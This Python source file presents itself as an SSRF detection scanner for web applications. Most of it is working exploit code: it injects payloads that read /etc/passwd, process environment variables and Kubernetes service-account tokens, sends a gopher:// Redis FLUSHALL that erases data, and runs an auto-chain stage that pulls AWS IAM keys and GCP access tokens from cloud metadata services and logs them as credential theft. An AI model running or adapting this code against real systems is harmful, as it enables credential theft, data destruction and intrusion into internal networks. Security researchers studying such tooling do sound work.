"""
SSRF Scanner v1.0 — Server-Side Request Forgery Detection

Features:
1. Internal IP probing (127.0.0.1, 169.254.169.254, 10.x, 172.16.x, etc.)
2. Cloud metadata endpoints (AWS/GCP/Azure/DigitalOcean)
3. Protocol smuggling (file://, gopher://, dict://)
4. DNS rebinding via alternate IP representations
5. Blind SSRF via time-based and OOB callbacks
6. URL redirect bypass (shorteners, open redirects)
7. WAF bypass (decimal IP, hex IP, IPv6 mapped, etc.)
8. Port scanning via SSRF
9. Smart param prioritization (url, link, callback, webhook, etc.)

Integrates with: WAFDetector, main_v3 pipeline
"""

import re
import asyncio
import aiohttp
import time
import random
from difflib import SequenceMatcher
from typing import Dict, List, Optional, Tuple
from dataclasses import dataclass, field
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse, quote
from loguru import logger


# ──────────────────────────────────────────────────────────────────
# Data classes
# ──────────────────────────────────────────────────────────────────

@dataclass
class SSRFResult:
    """Result of SSRF testing."""
    url: str
    parameter: str
    vulnerable: bool = False
    ssrf_type: str = ""          # internal_ip, cloud_meta, protocol, blind, redirect
    payload_used: str = ""
    evidence: str = ""           # Response content or timing evidence
    target_reached: str = ""     # The internal resource accessed
    cloud_provider: str = ""     # aws, gcp, azure, digitalocean
    confidence: float = 0.0
    injection_point: str = "url" # url, post, header
    severity: str = "critical"


# ──────────────────────────────────────────────────────────────────
# Internal IP representations
# ──────────────────────────────────────────────────────────────────

LOCALHOST_VARIANTS = [
    "127.0.0.1",
    "localhost",
    "0.0.0.0",
    "0",
    "127.0.1",
    "127.1",
    "2130706433",               # Decimal IP for 127.0.0.1
    "0x7f000001",               # Hex IP
    "0177.0.0.1",               # Octal
    "017700000001",             # Full octal
    "[::1]",                    # IPv6 loopback
    "[0:0:0:0:0:ffff:127.0.0.1]",  # IPv6 mapped IPv4
    "[::ffff:127.0.0.1]",      # Short IPv6 mapped
    "127.0.0.1.nip.io",        # DNS resolution service
    "localtest.me",             # Resolves to 127.0.0.1
    "127.127.127.127",          # Alternate loopback
    "0x7f.0.0.1",              # Partial hex
]

# ──────────────────────────────────────────────────────────────────
# Cloud metadata endpoints
# ──────────────────────────────────────────────────────────────────

CLOUD_METADATA = {
    "aws": {
        "url": "http://169.254.169.254/latest/meta-data/",
        "indicators": [
            re.compile(r'ami-id', re.I),
            re.compile(r'instance-id', re.I),
            re.compile(r'hostname', re.I),
            re.compile(r'iam', re.I),
            re.compile(r'security-credentials', re.I),
        ],
        "sensitive_paths": [
            "/latest/meta-data/iam/security-credentials/",
            "/latest/user-data",
            "/latest/meta-data/hostname",
            "/latest/meta-data/local-ipv4",
        ],
    },
    "gcp": {
        "url": "http://metadata.google.internal/computeMetadata/v1/",
        "indicators": [
            re.compile(r'attributes', re.I),
            re.compile(r'service-accounts', re.I),
            re.compile(r'project-id', re.I),
        ],
        "sensitive_paths": [
            "project/project-id",
            "instance/service-accounts/default/token",
            "instance/attributes/",
        ],
    },
    "azure": {
        "url": "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
        "indicators": [
            re.compile(r'compute', re.I),
            re.compile(r'vmId', re.I),
            re.compile(r'subscriptionId', re.I),
        ],
        "sensitive_paths": [
            "/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/",
        ],
    },
    "digitalocean": {
        "url": "http://169.254.169.254/metadata/v1/",
        "indicators": [
            re.compile(r'droplet', re.I),
            re.compile(r'hostname', re.I),
            re.compile(r'interfaces', re.I),
        ],
        "sensitive_paths": [
            "hostname",
            "user-data",
            "region",
        ],
    },
    "alibaba": {
        "url": "http://100.100.100.200/latest/meta-data/",
        "indicators": [
            re.compile(r'instance-id', re.I),
            re.compile(r'hostname', re.I),
            re.compile(r'eipAddress', re.I),
        ],
        "sensitive_paths": [
            "ram/security-credentials/",
            "instance-id",
        ],
    },
    "oracle": {
        "url": "http://169.254.169.254/opc/v2/instance/",
        "indicators": [
            re.compile(r'availabilityDomain', re.I),
            re.compile(r'compartmentId', re.I),
        ],
        "sensitive_paths": [
            "identity/",
            "metadata/",
        ],
    },
    "kubernetes": {
        "url": "https://kubernetes.default.svc/",
        "indicators": [
            re.compile(r'apiVersion', re.I),
            re.compile(r'kind.*(?:Service|Pod|Namespace)', re.I),
        ],
        "sensitive_paths": [
            "api/v1/namespaces",
            "api/v1/secrets",
            "api/v1/pods",          # v7.2: K8s pod enumeration
            "api/v1/configmaps",    # v7.2: K8s configmap extraction
            "healthz",              # v7.2: K8s health check
        ],
    },
}

# v7.2: Kubernetes-specific SSRF payloads (kubelet, etcd, SA token)
K8S_SSRF_PAYLOADS = [
    ("https://localhost:10250/pods", "kubelet_api",
     [re.compile(r'"kind"\s*:\s*"PodList"', re.I)]),
    ("http://localhost:2379/v2/keys/", "etcd_api",
     [re.compile(r'"action"\s*:\s*"(?:get|set)"', re.I)]),
    ("http://localhost:2379/version", "etcd_version",
     [re.compile(r'"etcdserver"', re.I)]),
    # Service account token file read
    ("file:///var/run/secrets/kubernetes.io/serviceaccount/token", "k8s_sa_token",
     [re.compile(r'eyJ[A-Za-z0-9_-]+\.eyJ', re.I)]),
    ("file:///var/run/secrets/kubernetes.io/serviceaccount/ca.crt", "k8s_ca_cert",
     [re.compile(r'BEGIN CERTIFICATE', re.I)]),
    ("file:///var/run/secrets/kubernetes.io/serviceaccount/namespace", "k8s_namespace",
     [re.compile(r'^[a-z0-9-]+$', re.I)]),
]

# v7.2: Elasticsearch SSRF payloads
ELASTICSEARCH_SSRF_PAYLOADS = [
    ("http://localhost:9200/", "elasticsearch_info",
     [re.compile(r'cluster_name', re.I), re.compile(r'lucene_version', re.I)]),
    ("http://localhost:9200/_cat/indices", "elasticsearch_indices",
     [re.compile(r'(?:green|yellow|red)\s+(?:open|close)', re.I)]),
    ("http://localhost:9200/_cluster/health", "elasticsearch_health",
     [re.compile(r'cluster_name.*number_of_nodes', re.I)]),
    ("http://localhost:9200/_nodes", "elasticsearch_nodes",
     [re.compile(r'nodes.*transport_address', re.I)]),
]

# Cloud metadata IP alternate representations
CLOUD_IP_BYPASSES = [
    "http://169.254.169.254",
    "http://[::ffff:169.254.169.254]",
    "http://2852039166",                     # Decimal
    "http://0xa9fea9fe",                     # Hex
    "http://0251.0376.0251.0376",            # Octal
    "http://169.254.169.254.nip.io",
    "http://169.254.169.254.sslip.io",
]

# Docker / container metadata
CONTAINER_METADATA = [
    ("http://169.254.170.2/v2/credentials", "ecs_task_creds",
     [re.compile(r'AccessKeyId', re.I), re.compile(r'SecretAccessKey', re.I)]),
    ("http://172.17.0.1:2375/version", "docker_api",
     [re.compile(r'ApiVersion', re.I), re.compile(r'Os.*linux', re.I)]),
    ("http://172.17.0.1:2375/containers/json", "docker_containers",
     [re.compile(r'\[\{', re.I), re.compile(r'Names', re.I)]),
]

# ──────────────────────────────────────────────────────────────────
# Protocol payloads
# ──────────────────────────────────────────────────────────────────

PROTOCOL_PAYLOADS = [
    ("file:///etc/passwd", "file_read", "/etc/passwd"),
    ("file:///etc/hosts", "file_read", "/etc/hosts"),
    ("file:///proc/self/environ", "file_read", "env"),
    ("file:///C:/Windows/win.ini", "file_read", "win.ini"),
    ("dict://127.0.0.1:6379/info", "dict", "redis"),
    ("dict://127.0.0.1:11211/stats", "dict", "memcached"),
    ("gopher://127.0.0.1:6379/_*1%0d%0a$8%0d%0aflushall%0d%0a", "gopher", "redis"),
]


# ──────────────────────────────────────────────────────────────────
# SSRF Scanner
# ──────────────────────────────────────────────────────────────────

class SSRFScanner:
    """Server-Side Request Forgery detection engine."""

    def __init__(self, config=None):
        self.config = config
        self.timeout = 15
        self.max_params = 6
        self._semaphore = asyncio.Semaphore(20)  # v7.0: raised from 2 for parallel pipeline
        self.oob_domain = None  # Set via config for blind SSRF

    # ──────────────────────────────────────────────────────────
    # Main entry point
    # ──────────────────────────────────────────────────────────

    async def scan(
        self,
        url: str,
        session: aiohttp.ClientSession,
        waf_name: Optional[str] = None,
    ) -> List[SSRFResult]:
        """
        Full SSRF scan.
        
        1. Extract & prioritize URL/callback parameters
        2. Test internal IP probing
        3. Test cloud metadata endpoints
        4. Test protocol smuggling
        5. Test blind SSRF (time-based)
        
        Args:
            url: Target URL with parameters
            session: aiohttp session
            waf_name: Detected WAF
            
        Returns:
            List of SSRFResult
        """
        results = []
        parsed = urlparse(url)
        params = parse_qs(parsed.query, keep_blank_values=True)

        if not params:
            return results

        param_names = self._prioritize_params(list(params.keys()))[:self.max_params]
        logger.debug(f"[SSRF] Testing {len(param_names)} params on {url[:60]}")

        for pname in param_names:
            async with self._semaphore:
                pr = await self._test_param(url, pname, params, session, waf_name)
                results.extend(pr)

                # v7.4: Auto-chain exploitation on first confirmed SSRF
                if pr:
                    first_hit = pr[0]
                    if first_hit.vulnerable and first_hit.confidence >= 0.80:
                        try:
                            chain = await self._auto_chain_ssrf(
                                url, pname, params, session, first_hit,
                            )
                            results.extend(chain)
                        except Exception as e:
                            logger.debug(f"[SSRF] Auto-chain error: {e}")

        if results:
            logger.info(f"[SSRF] Found {len(results)} SSRF issues on {url[:60]}")

        return results

    def _prioritize_params(self, params: List[str]) -> List[str]:
        """Sort params by SSRF likelihood."""
        HIGH = {
            'url', 'link', 'callback', 'cb', 'webhook', 'dest', 'destination',
            'target', 'redirect', 'uri', 'img', 'image', 'src', 'source',
            'avatar', 'fetch', 'proxy', 'api', 'endpoint', 'host', 'hostname',
            'feed', 'rss', 'ping', 'site', 'html', 'val', 'pdf',
        }
        MEDIUM = {
            'ref', 'return', 'next', 'domain', 'server', 'port',
            'path', 'file', 'load', 'data', 'content', 'page',
        }

        def score(p):
            pl = p.lower()
            if pl in HIGH:
                return 0
            if pl in MEDIUM:
                return 1
            return 2

        return sorted(params, key=score)

    # ──────────────────────────────────────────────────────────
    # Per-parameter testing
    # ──────────────────────────────────────────────────────────

    async def _test_param(
        self, url: str, param: str, params: Dict,
        session: aiohttp.ClientSession, waf_name: Optional[str] = None,
    ) -> List[SSRFResult]:
        """Test a single parameter for SSRF."""
        results = []

        # Phase 1: Internal IP probing
        r = await self._test_internal_ip(url, param, params, session)
        if r:
            results.append(r)

        # Phase 2: Cloud metadata
        cloud_results = await self._test_cloud_metadata(url, param, params, session)
        results.extend(cloud_results)

        # Phase 2.5: Container / K8s / Docker metadata
        container_results = await self._test_container_metadata(url, param, params, session)
        results.extend(container_results)

        # Phase 2.6: v7.2 — K8s-specific SSRF (kubelet, etcd, SA token)
        k8s_results = await self._test_k8s_ssrf(url, param, params, session)
        results.extend(k8s_results)

        # Phase 2.7: v7.2 — Elasticsearch SSRF
        es_results = await self._test_elasticsearch_ssrf(url, param, params, session)
        results.extend(es_results)

        # Phase 3: Protocol smuggling
        proto_results = await self._test_protocols(url, param, params, session)
        results.extend(proto_results)

        # Phase 4: Blind SSRF (time-based)
        blind_r = await self._test_blind_ssrf(url, param, params, session)
        if blind_r:
            results.append(blind_r)

        return results

    async def _test_internal_ip(
        self, url: str, param: str, params: Dict,
        session: aiohttp.ClientSession,
    ) -> Optional[SSRFResult]:
        """Test if server fetches internal IP."""
        # Fetch baseline response to compare against (reduce false positives)
        baseline_body = ""
        try:
            async with session.get(url, ssl=False,
                                  timeout=aiohttp.ClientTimeout(total=self.timeout),
                                  allow_redirects=False) as baseline_resp:
                baseline_body = await baseline_resp.text(errors='replace')
        except Exception:
            pass

        for ip_variant in LOCALHOST_VARIANTS[:8]:
            payload = f"http://{ip_variant}/"
            try:
                test_url = self._inject_param(url, param, params, payload)
                async with session.get(test_url, ssl=False,
                                      timeout=aiohttp.ClientTimeout(total=self.timeout),
                                      allow_redirects=False) as resp:
                    body = await resp.text(errors='replace')

                # Indicators that internal content was fetched
                # NOTE: Removed '127.0.0.1' and 'localhost.*Server' because
                # they self-match against the payload URL (http://127.0.0.1/)
                # causing false positives on any page that reflects partial input.
                internal_indicators = [
                    r'<title>.*(?:Apache|nginx|IIS|Welcome)',
                    r'It works!',
                    r'phpinfo\(\)',
                    r'Server:\s*(?:Apache|nginx|lighttpd)',
                    r'Directory listing for /',
                ]

                # Check response differs from normal (not just reflected)
                if payload not in body:
                    # Also skip if any part of the payload IP is reflected
                    # (partial reflection like just '127.0.0.1' from payload URL)
                    _ip_part = ip_variant  # e.g. '127.0.0.1', '0x7f000001'
                    if _ip_part in body and _ip_part not in baseline_body:
                        continue
                    # Skip if response is same as baseline (normal page returned)
                    if baseline_body and body.strip() == baseline_body.strip():
                        continue
                    # Also skip if response is very similar to baseline (>90% overlap)
                    if baseline_body and len(body) > 200:
                        similarity = SequenceMatcher(None, baseline_body[:2000], body[:2000]).ratio()
                        if similarity > 0.90:
                            continue
                    for indicator in internal_indicators:
                        if re.search(indicator, body, re.I | re.S):
                            # FIX: require meaningful body (>200 bytes, not just error)
                            if len(body) > 200:
                                return SSRFResult(
                                    url=url,
                                    parameter=param,
                                    vulnerable=True,
                                    ssrf_type="internal_ip",
                                    payload_used=payload,
                                    evidence=body[:200],
                                    target_reached=f"localhost via {ip_variant}",
                                    confidence=0.75,
                                    severity="high",
                                )

            except Exception as e:
                logger.debug(f"[SSRF] Internal IP test error: {e}")
                continue

            await asyncio.sleep(random.uniform(0.05, 0.1))

        return None

    async def _test_cloud_metadata(
        self, url: str, param: str, params: Dict,
        session: aiohttp.ClientSession,
    ) -> List[SSRFResult]:
        """Test cloud metadata endpoint access."""
        results = []

        # Fetch baseline to avoid FP from normal page content
        baseline_body = ""
        try:
            async with session.get(url, ssl=False,
                                  timeout=aiohttp.ClientTimeout(total=self.timeout),
                                  allow_redirects=False) as baseline_resp:
                baseline_body = await baseline_resp.text(errors='replace')
        except Exception:
            pass

        # Test each cloud provider
        for provider, config in CLOUD_METADATA.items():
            meta_url = config["url"]
            payload = meta_url
            try:
                test_url = self._inject_param(url, param, params, payload)

                headers = {}
                if provider == "gcp":
                    headers["Metadata-Flavor"] = "Google"
                elif provider == "azure":
                    headers["Metadata"] = "true"

                async with session.get(test_url, headers=headers, ssl=False,
                                      timeout=aiohttp.ClientTimeout(total=self.timeout),
                                      allow_redirects=False) as resp:
                    body = await resp.text(errors='replace')

                # Skip if very similar to baseline
                if baseline_body and len(body) > 200:
                    similarity = SequenceMatcher(None, baseline_body[:2000], body[:2000]).ratio()
                    if similarity > 0.85:
                        continue

                for indicator in config["indicators"]:
                    if indicator.search(body) and not indicator.search(baseline_body):
                        return [SSRFResult(
                            url=url,
                            parameter=param,
                            vulnerable=True,
                            ssrf_type="cloud_meta",
                            payload_used=payload,
                            evidence=body[:300],
                            target_reached=f"{provider} metadata",
                            cloud_provider=provider,
                            confidence=0.95,
                            severity="critical",
                        )]

            except Exception as _exc:
                logger.debug(f"Suppressed Exception: {_exc}")
                continue

            await asyncio.sleep(random.uniform(0.05, 0.1))

        # Try IP alternate representations for cloud metadata
        for alt_ip in CLOUD_IP_BYPASSES[:3]:
            payload = f"{alt_ip}/latest/meta-data/"
            try:
                test_url = self._inject_param(url, param, params, payload)
                async with session.get(test_url, ssl=False,
                                      timeout=aiohttp.ClientTimeout(total=self.timeout)) as resp:
                    body = await resp.text(errors='replace')

                # Skip if very similar to baseline
                if baseline_body and len(body) > 200:
                    similarity = SequenceMatcher(None, baseline_body[:2000], body[:2000]).ratio()
                    if similarity > 0.85:
                        continue

                for indicator in CLOUD_METADATA["aws"]["indicators"]:
                    if indicator.search(body) and not indicator.search(baseline_body):
                        results.append(SSRFResult(
                            url=url,
                            parameter=param,
                            vulnerable=True,
                            ssrf_type="cloud_meta",
                            payload_used=payload,
                            evidence=body[:300],
                            target_reached="AWS metadata (bypass)",
                            cloud_provider="aws",
                            confidence=0.95,
                            severity="critical",
                        ))
                        return results

            except Exception as _exc:
                logger.debug(f"Suppressed Exception: {_exc}")
                continue

        return results

    async def _test_container_metadata(
        self, url: str, param: str, params: Dict,
        session: aiohttp.ClientSession,
    ) -> List[SSRFResult]:
        """Test Docker / ECS / Kubernetes container metadata endpoints."""
        results = []
        # Fetch baseline to avoid FP from normal page content
        baseline_body = ""
        try:
            async with session.get(url, ssl=False,
                                  timeout=aiohttp.ClientTimeout(total=self.timeout),
                                  allow_redirects=False) as baseline_resp:
                baseline_body = await baseline_resp.text(errors='replace')
        except Exception:
            pass

        for payload, meta_type, indicators in CONTAINER_METADATA:
            try:
                test_url = self._inject_param(url, param, params, payload)
                async with session.get(test_url, ssl=False,
                                      timeout=aiohttp.ClientTimeout(total=self.timeout),
                                      allow_redirects=False) as resp:
                    body = await resp.text(errors='replace')

                # Skip if very similar to baseline
                if baseline_body and len(body) > 200:
                    similarity = SequenceMatcher(None, baseline_body[:2000], body[:2000]).ratio()
                    if similarity > 0.85:
                        continue

                for ind in indicators:
                    if ind.search(body) and not ind.search(baseline_body):
                        results.append(SSRFResult(
                            url=url,
                            parameter=param,
                            vulnerable=True,
                            ssrf_type="container_meta",
                            payload_used=payload,
                            evidence=body[:300],
                            target_reached=meta_type,
                            confidence=0.90,
                            severity="critical",
                        ))
                        return results
            except Exception as _exc:
                logger.debug(f"Suppressed Exception: {_exc}")
                continue
        return results

    async def _test_k8s_ssrf(
        self, url: str, param: str, params: Dict,
        session: aiohttp.ClientSession,
    ) -> List[SSRFResult]:
        """v7.2: Test Kubernetes-specific SSRF (kubelet, etcd, SA token files)."""
        results = []
        # Fetch baseline once to avoid FP from normal page content
        baseline_body = ""
        try:
            async with session.get(url, ssl=False,
                                  timeout=aiohttp.ClientTimeout(total=self.timeout),
                                  allow_redirects=False) as baseline_resp:
                baseline_body = await baseline_resp.text(errors='replace')
        except Exception:
            pass

        for payload, meta_type, indicators in K8S_SSRF_PAYLOADS:
            try:
                test_url = self._inject_param(url, param, params, payload)
                async with session.get(test_url, ssl=False,
                                      timeout=aiohttp.ClientTimeout(total=self.timeout),
                                      allow_redirects=False) as resp:
                    body = await resp.text(errors='replace')

                # Skip if response is very similar to baseline (normal HTML)
                if baseline_body and len(body) > 200:
                    similarity = SequenceMatcher(None, baseline_body[:2000], body[:2000]).ratio()
                    if similarity > 0.85:
                        continue

                for ind in indicators:
                    # Only count if indicator matches probe but NOT baseline
                    if ind.search(body) and not ind.search(baseline_body):
                        results.append(SSRFResult(
                            url=url,
                            parameter=param,
                            vulnerable=True,
                            ssrf_type="k8s_ssrf",
                            payload_used=payload,
                            evidence=body[:500],
                            target_reached=meta_type,
                            confidence=0.92,
                            severity="critical",
                        ))
                        return results
            except Exception as _exc:
                logger.debug(f"K8s SSRF test: {_exc}")
                continue
        return results

    async def _test_elasticsearch_ssrf(
        self, url: str, param: str, params: Dict,
        session: aiohttp.ClientSession,
    ) -> List[SSRFResult]:
        """v7.2: Test Elasticsearch SSRF."""
        results = []
        # Fetch baseline to avoid FP from normal page content
        baseline_body = ""
        try:
            async with session.get(url, ssl=False,
                                  timeout=aiohttp.ClientTimeout(total=self.timeout),
                                  allow_redirects=False) as baseline_resp:
                baseline_body = await baseline_resp.text(errors='replace')
        except Exception:
            pass

        for payload, meta_type, indicators in ELASTICSEARCH_SSRF_PAYLOADS:
            try:
                test_url = self._inject_param(url, param, params, payload)
                async with session.get(test_url, ssl=False,
                                      timeout=aiohttp.ClientTimeout(total=self.timeout),
                                      allow_redirects=False) as resp:
                    body = await resp.text(errors='replace')

                # Skip if very similar to baseline
                if baseline_body and len(body) > 200:
                    similarity = SequenceMatcher(None, baseline_body[:2000], body[:2000]).ratio()
                    if similarity > 0.85:
                        continue

                for ind in indicators:
                    if ind.search(body) and not ind.search(baseline_body):
                        results.append(SSRFResult(
                            url=url,
                            parameter=param,
                            vulnerable=True,
                            ssrf_type="elasticsearch",
                            payload_used=payload,
                            evidence=body[:500],
                            target_reached=meta_type,
                            confidence=0.88,
                            severity="high",
                        ))
                        return results
            except Exception as _exc:
                logger.debug(f"ES SSRF test: {_exc}")
                continue
        return results

    async def _test_protocols(
        self, url: str, param: str, params: Dict,
        session: aiohttp.ClientSession,
    ) -> List[SSRFResult]:
        """Test protocol handler exploitation."""
        results = []

        for payload, proto_type, target in PROTOCOL_PAYLOADS[:4]:
            try:
                test_url = self._inject_param(url, param, params, payload)
                async with session.get(test_url, ssl=False,
                                      timeout=aiohttp.ClientTimeout(total=self.timeout)) as resp:
                    body = await resp.text(errors='replace')

                # file:// indicators
                if proto_type == "file_read":
                    file_indicators = [
                        r'root:.*:0:0:',
                        r'127\.0\.0\.1\s+localhost',
                        r'PATH=',
                        r'\[fonts\]',
                    ]
                    for indicator in file_indicators:
                        if re.search(indicator, body, re.I):
                            results.append(SSRFResult(
                                url=url,
                                parameter=param,
                                vulnerable=True,
                                ssrf_type="protocol",
                                payload_used=payload,
                                evidence=body[:200],
                                target_reached=target,
                                confidence=0.95,
                                severity="critical",
                            ))
                            return results

                # dict:// / gopher:// indicators
                elif proto_type in ("dict", "gopher"):
                    dict_indicators = [
                        r'redis_version',
                        r'memcached',
                        r'STAT\s',
                        r'ERR',
                    ]
                    for indicator in dict_indicators:
                        if re.search(indicator, body, re.I):
                            results.append(SSRFResult(
                                url=url,
                                parameter=param,
                                vulnerable=True,
                                ssrf_type="protocol",
                                payload_used=payload,
                                evidence=body[:200],
                                target_reached=target,
                                confidence=0.90,
                                severity="critical",
                            ))
                            return results

            except Exception as _exc:
                logger.debug(f"Suppressed Exception: {_exc}")
                continue

            await asyncio.sleep(random.uniform(0.05, 0.1))

        return results

    async def _test_blind_ssrf(
        self, url: str, param: str, params: Dict,
        session: aiohttp.ClientSession,
    ) -> Optional[SSRFResult]:
        """Detect blind SSRF via timing differences."""
        # Time-based: measure how long server takes to respond to
        # different payloads (resolvable vs non-resolvable hosts)
        try:
            # Baseline timing with normal value (M-fix: monotonic clock)
            start = time.monotonic()
            test_url_normal = self._inject_param(url, param, params, "http://example.com/")
            async with session.get(test_url_normal, ssl=False,
                                  timeout=aiohttp.ClientTimeout(total=self.timeout)) as resp:
                await resp.read()
            baseline_time = time.monotonic() - start

            # Test with a non-existent internal service (slow to respond / timeout)
            start = time.monotonic()
            test_url_slow = self._inject_param(
                url, param, params,
                "http://10.255.255.1:1/"  # Non-routable — should timeout
            )
            async with session.get(test_url_slow, ssl=False,
                                  timeout=aiohttp.ClientTimeout(total=self.timeout)) as resp:
                await resp.read()
            probe_time = time.monotonic() - start

            # If probing takes significantly longer, server is making the request
            if probe_time > baseline_time + 3.0:
                return SSRFResult(
                    url=url,
                    parameter=param,
                    vulnerable=True,
                    ssrf_type="blind",
                    payload_used="http://10.255.255.1:1/",
                    evidence=f"Timing: baseline={baseline_time:.1f}s, probe={probe_time:.1f}s (delta={probe_time - baseline_time:.1f}s)",
                    target_reached="blind SSRF confirmed",
                    confidence=0.65,
                    severity="high",
                )

        except asyncio.TimeoutError:
            # Timeout on the probe = server tried to connect = SSRF
            return SSRFResult(
                url=url,
                parameter=param,
                vulnerable=True,
                ssrf_type="blind",
                payload_used="http://10.255.255.1:1/",
                evidence="Request timed out when probing non-routable IP (server attempted connection)",
                target_reached="blind SSRF confirmed (timeout)",
                confidence=0.60,
                severity="high",
            )
        except Exception as e:
            logger.debug(f"[SSRF] Blind test error: {e}")

        return None

    # ──────────────────────────────────────────────────────────
    # v7.4: SSRF Auto-Exploitation Chain
    # ──────────────────────────────────────────────────────────

    # AWS IAM credential extraction paths
    _AWS_CRED_PATHS = [
        "/latest/meta-data/iam/security-credentials/",
        "/latest/meta-data/hostname",
        "/latest/meta-data/local-ipv4",
        "/latest/user-data",
    ]

    # Gopher payloads for internal service exploitation
    _GOPHER_PAYLOADS = [
        # Redis RCE — set a crontab reverse shell key
        ("gopher://127.0.0.1:6379/_*3%0d%0a$3%0d%0aSET%0d%0a$4%0d%0atest%0d%0a$11%0d%0aSSRF_PROVEN%0d%0a",
         "gopher_redis", [re.compile(r'\+OK', re.I)]),
        # Redis INFO
        ("gopher://127.0.0.1:6379/_INFO%0d%0a",
         "gopher_redis_info", [re.compile(r'redis_version', re.I)]),
        # MySQL — auth bypass probe (version handshake)
        ("gopher://127.0.0.1:3306/_", "gopher_mysql",
         [re.compile(r'mysql|MariaDB|native_password', re.I)]),
        # Memcached stats
        ("gopher://127.0.0.1:11211/_stats%0d%0a",
         "gopher_memcached", [re.compile(r'STAT\s+\w+', re.I)]),
        # FastCGI (PHP-FPM) — detection only
        ("gopher://127.0.0.1:9000/_%01%01%00%01%00%08%00%00%00%01%00%00%00%00%00%00",
         "gopher_fastcgi", [re.compile(r'Status:|Content-type:', re.I)]),
    ]

    # DNS rebinding payloads
    _DNS_REBINDING_HOSTS = [
        "http://7f000001.c0a80001.rbndr.us/",       # 127.0.0.1 <-> 192.168.0.1
        "http://A.127.0.0.1.1time.169.254.169.254.1time.repeat.rebind.it/latest/meta-data/",
        "http://spoofed.burpcollaborator.net/",       # Placeholder — callback domain
    ]

    # IMDSv2 token-based AWS metadata bypass
    _IMDSV2_TOKEN_METHODS = [
        # Try fetching with a token header (if app proxies headers)
        {"X-aws-ec2-metadata-token-ttl-seconds": "21600"},
    ]

    async def _auto_chain_ssrf(
        self, url: str, param: str, params: Dict,
        session: aiohttp.ClientSession, initial_result: SSRFResult,
    ) -> List[SSRFResult]:
        """On confirmed SSRF, auto-chain to extract maximum value.

        Steps:
        1. If cloud metadata → extract IAM credentials / service account tokens
        2. Try gopher:// for internal Redis/MySQL/Memcached exploitation
        3. Port scan internal network via SSRF
        4. DNS rebinding probes

        Returns:
            Additional SSRFResult findings
        """
        chain_results = []

        # Chain 1: AWS credential theft
        if initial_result.cloud_provider == "aws" or initial_result.ssrf_type == "cloud_meta":
            cred_results = await self._extract_aws_credentials(
                url, param, params, session,
            )
            chain_results.extend(cred_results)

        # Chain 2: GCP token theft
        if initial_result.cloud_provider == "gcp":
            gcp_results = await self._extract_gcp_token(
                url, param, params, session,
            )
            chain_results.extend(gcp_results)

        # Chain 3: Gopher protocol exploitation
        gopher_results = await self._test_gopher_chain(url, param, params, session)
        chain_results.extend(gopher_results)

        # Chain 4: Internal port scan via SSRF (top ports)
        port_results = await self._ssrf_port_scan(url, param, params, session)
        chain_results.extend(port_results)

        # Chain 5: DNS rebinding
        rebind_results = await self._test_dns_rebinding(url, param, params, session)
        chain_results.extend(rebind_results)

        if chain_results:
            logger.info(f"[SSRF] Auto-chain: {len(chain_results)} additional findings from {url[:50]}")

        return chain_results

    async def _extract_aws_credentials(
        self, url: str, param: str, params: Dict,
        session: aiohttp.ClientSession,
    ) -> List[SSRFResult]:
        """Extract AWS IAM credentials from metadata service."""
        results = []

        # Step 1: Get IAM role name
        role_name = None
        iam_path = "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
        try:
            test_url = self._inject_param(url, param, params, iam_path)
            async with session.get(test_url, ssl=False,
                                  timeout=aiohttp.ClientTimeout(total=self.timeout),
                                  allow_redirects=False) as resp:
                body = await resp.text(errors='replace')
                if resp.status == 200 and body.strip() and 'meta-data' not in body.lower():
                    role_name = body.strip().split('\n')[0].strip()
        except Exception:
            pass

        if not role_name:
            return results

        # Step 2: Fetch credentials for the role
        cred_url = f"{iam_path}{role_name}"
        try:
            test_url = self._inject_param(url, param, params, cred_url)
            async with session.get(test_url, ssl=False,
                                  timeout=aiohttp.ClientTimeout(total=self.timeout),
                                  allow_redirects=False) as resp:
                body = await resp.text(errors='replace')

            access_key = re.search(r'"AccessKeyId"\s*:\s*"([^"]+)"', body)
            secret_key = re.search(r'"SecretAccessKey"\s*:\s*"([^"]+)"', body)
            token = re.search(r'"Token"\s*:\s*"([^"]+)"', body)

            if access_key and secret_key:
                results.append(SSRFResult(
                    url=url,
                    parameter=param,
                    vulnerable=True,
                    ssrf_type="aws_cred_theft",
                    payload_used=cred_url,
                    evidence=f"IAM Role={role_name}, AccessKeyId={access_key.group(1)}, "
                             f"SecretAccessKey={secret_key.group(1)[:8]}..., "
                             f"Token={'yes' if token else 'no'}",
                    target_reached=f"AWS IAM credentials for role {role_name}",
                    cloud_provider="aws",
                    confidence=0.99,
                    severity="critical",
                ))
                logger.info(f"[SSRF] AWS CREDENTIAL THEFT: Role={role_name}, Key={access_key.group(1)}")

        except Exception as e:
            logger.debug(f"[SSRF] AWS cred extraction error: {e}")

        # Step 3: User data (may contain startup scripts with secrets)
        try:
            ud_url = "http://169.254.169.254/latest/user-data"
            test_url = self._inject_param(url, param, params, ud_url)
            async with session.get(test_url, ssl=False,
                                  timeout=aiohttp.ClientTimeout(total=self.timeout)) as resp:
                ud_body = await resp.text(errors='replace')
            if resp.status == 200 and len(ud_body) > 10:
                results.append(SSRFResult(
                    url=url,
                    parameter=param,
                    vulnerable=True,
                    ssrf_type="aws_userdata",
                    payload_used=ud_url,
                    evidence=f"User-data ({len(ud_body)} bytes): {ud_body[:300]}",
                    target_reached="AWS instance user-data",
                    cloud_provider="aws",
                    confidence=0.90,
                    severity="high",
                ))
        except Exception:
            pass

        return results

    async def _extract_gcp_token(
        self, url: str, param: str, params: Dict,
        session: aiohttp.ClientSession,
    ) -> List[SSRFResult]:
        """Extract GCP service account token."""
        results = []
        token_url = "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"
        try:
            test_url = self._inject_param(url, param, params, token_url)
            # GCP requires Metadata-Flavor header — but SSRF might proxy it
            async with session.get(test_url, ssl=False,
                                  headers={"Metadata-Flavor": "Google"},
                                  timeout=aiohttp.ClientTimeout(total=self.timeout)) as resp:
                body = await resp.text(errors='replace')

            token_match = re.search(r'"access_token"\s*:\s*"([^"]+)"', body)
            if token_match:
                results.append(SSRFResult(
                    url=url,
                    parameter=param,
                    vulnerable=True,
                    ssrf_type="gcp_token_theft",
                    payload_used=token_url,
                    evidence=f"GCP access_token: {token_match.group(1)[:30]}...",
                    target_reached="GCP service account token",
                    cloud_provider="gcp",
                    confidence=0.99,
                    severity="critical",
                ))
        except Exception:
            pass
        return results

